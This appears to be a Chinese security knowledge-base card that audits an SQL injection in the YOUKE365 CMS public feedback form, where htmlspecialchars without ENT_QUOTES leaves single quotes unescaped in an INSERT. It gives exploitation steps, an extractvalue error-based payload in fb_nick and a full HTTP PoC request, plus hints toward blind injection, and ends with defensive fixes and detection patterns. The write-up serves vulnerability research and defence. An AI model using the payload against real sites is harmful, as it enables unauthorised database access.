---
id: web-generic-sqli-youke365-feedback-htmlspecialchars-default-single-quote-insert
title: YOUKE365 留言 feedback 的 I() 默认 htmlspecialchars 不带 flags：单引号未转义拼进 INSERT，fb_nick 闭合 VALUES 元组用 extractvalue 报错注入（留言仅管理员可见且报错被屏蔽，利用受限）
type: scenario
domain: web
path: web/generic/sqli
technique: youke365-feedback-i-htmlspecialchars-default-insert-sqli
tags:
- php
- sqli
- insert
- htmlspecialchars
- single-quote
- code-audit
- cms
- youke365
- extractvalue
- error-based
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
affected_versions: v1.0.8 Build 20180523（原文后台截图显示的版本号，作者审计的最新版）
verification:
  verified_by: verifier-V1444
  verified_at: '2026-12-20T23:39:03+08:00'
  notes: 已对照原文与图8-15核对：I() 默认 htmlspecialchars 不带 flags（图9）、htmlspecialchars 默认 ENT_COMPAT 单引号不转义（图10/11）、feedback 校验与 Db->insert（图8/12/13）、调试器 $strSql 单引号未过滤（图14）、extractvalue 报错 '~youke365'（图15）均与原文一致；原文指出屏蔽报错且留言仅管理员可见、利用受限，卡内已注明；affected_versions 取原文后台截图的 v1.0.8 Build 20180523。未实测。
url: /docs/web/generic/sqli/web-generic-sqli-youke365-feedback-htmlspecialchars-default-single-quote-insert/
draft: false
kb_aliases:
- YOUKE365 feedback SQL 注入
- I() 默认 htmlspecialchars 注入
- htmlspecialchars 单引号未转义 INSERT
- fb_nick 注入
- extractvalue 报错注入
- 留言板 INSERT 注入
---

## 一句话结论

YOUKE365 的 `I()` 函数在未指定 filter 时默认调用不带 flags 的 `htmlspecialchars($v)`（PHP 8.1 前默认 ENT_COMPAT，只转义双引号、**不转义单引号**）。公开留言接口 `POST /home/feedback.html` 用 `I('post.nick')` 等取 `fb_nick`/`fb_email`/`fb_content`，过了非空、邮箱、内容长度 ≥20、验证码等校验后原样拼进 `$Db->insert('feedback', …)` 的 INSERT；`fb_nick` 里的单引号可闭合 VALUES 元组，在 INSERT 中注入。原文用 `fb_nick=123','123','123' or extractvalue(1,concat(0x7e,database()))) #` 在显示报错的环境下触发 `XPATH syntax error: '~youke365'` 读出库名；该 CMS 默认屏蔽报错且留言仅管理员可见，利用受限。

## 原理

- **I() 的默认过滤**：`elseif (isset($input[$name])) { $data = $input[$name]; … $filters = isset($filter) ? $filter : 'htmlspecialchars'; if ($filters) { $filters = explode(',', $filters); foreach ($filters as $filter) { if (function_exists($filter)) { $data = is_array($data) ? array_map_recursive($filter, $data) : $filter($data); …`（图 9）——调用 `htmlspecialchars` 时没传 `flags`。
- **flags 默认值**：`htmlspecialchars(string, flags, …)` 的 `flags` 默认 `ENT_COMPAT`（只编码双引号，单引号不编码）；PHP 手册预定义字符表里 `'` 只有在设置 `ENT_QUOTES` 等时才转成 `&#039;`（图 10、11）。SQL 字符串用单引号包裹，单引号仍是闭合符。
- **feedback.php 逻辑**（图 8、12、13）：
  - `if (I('post.action') == 'send') { $fb_nick = I('post.nick'); $fb_email = I('post.email'); $fb_content = I('post.content'); $check_code = I('post.checkcode', default '', filter 'strtolower'); … }`
  - 校验：`fb_nick` 非空；`fb_email` 过 `is_valid_email()`；`fb_content` 非空且 `strlen < 20` 报错；`check_code` 非空且与 `$_SESSION['code']` 相等，否则 `unset($_SESSION['code'])` 并提示验证码错误。
  - `$data = array('fb_nick'=>$fb_nick, 'fb_email'=>$fb_email, 'fb_content'=>$fb_content, 'fb_date'=>$fb_date); $Db->insert('feedback', $data);`
- **落库 SQL**（图 14，调试器里看到）：`INSERT INTO `yk365_feedback` (`fb_nick`,`fb_email`,`fb_content`,`fb_date`) VALUES ('123','123@qq.com','…','1534056939')`——单引号未转义，直接闭合注入。
- **报错注入可用性**：原文在本地环境未屏蔽数据库报错，`extractvalue` 的 XPath 错误把库名 `~youke365` 打回页面（图 15）；但作者同时指出目标 CMS 会屏蔽报错信息、留言内容只有管理员能查看，所以实际利用受限。

## 触发条件

- 目标为 YOUKE365（原文审计最新版 v1.0.8 Build 20180523），留言功能开放；需通过图形验证码（`checkcode` 与 `$_SESSION['code']` 一致）。
- PHP < 8.1（或显式没加 ENT_QUOTES）的 `htmlspecialchars` 默认行为下，单引号不转义。
- 想用报错注入需数据库错误未被屏蔽（原文环境）；否则只能盲注或等管理员查看时回读。

## 利用步骤

1. 打开留言页，抓请求：`POST /home/feedback.html`，参数 `nick`、`email`、`content`、`checkcode`、`action=send`（原文抓包 `nick=123%27&email=123&content=123&checkcode=2640&action=send`，图 12）。
2. 确认单引号未被转义：在 `$Db->insert` 下断点，看 `$strSql` 中 `VALUES ('123',…)` 是否原样出现单引号（图 14）。
3. 构造 `fb_nick` 闭合：`123','123','123' or extractvalue(1,concat(0x7e,database()))) #`，拼出：
   `INSERT INTO yk365_feedback (fb_nick,fb_email,fb_content,fb_date) VALUES ('123','123','123' or extractvalue(1,concat(0x7e,database()))) #,'123@qq.com','…','1534056939')`
   `#` 注释掉模板剩余部分，MySQL 返回 `XPATH syntax error: '~youke365'`（图 15）。
4. 把 `database()` 换成子查询即可读表/列/数据；若报错被屏蔽，可改时间盲注（sleep）或看能否在管理员后台留言列表回读（原文未给）。

## PoC

```http
POST /home/feedback.html HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

nick=123','123','123' or extractvalue(1,concat(0x7e,database()))) #&email=123@qq.com&content=1231231231223123123123123123122222222222222222222222222222222222222222222222222222&checkcode=<当前验证码>&action=send
```

## 变体与关联

- 同一根因的通用卡：[[web-generic-sqli-insert-htmlspecialchars-single-quote-tuple-values-readback]]（htmlspecialchars 默认不转义单引号 + INSERT VALUES 元组闭合，通过前台列表回读）。
- 同文章：[[web-generic-sqli-youke365-member-article-title-copy-from-copy-url-insert]]、[[web-generic-sqli-youke365-member-login-open-id-update-set-user-type-admin]]。
- 变体：同 CMS 里其它 `I()` 未带 filter 的字段（`art_title`、`open_id` 等）同样受 I() 默认 htmlspecialchars 影响。
- 边界：验证码不通过直接返回；内容长度限制（≥20）只是校验，不阻止 payload。

## 检测与防御

- 过滤：`htmlspecialchars` 必须显式加 `ENT_QUOTES`（或改用 `addslashes`/参数化）；SQL 一律用预处理语句，不拼字符串。
- 检测：留言字段出现单引号并引发 SQL 报错/延迟（extractvalue、sleep）；WAF 关注 `extractvalue(`、`#` 等在表单字段中的出现。
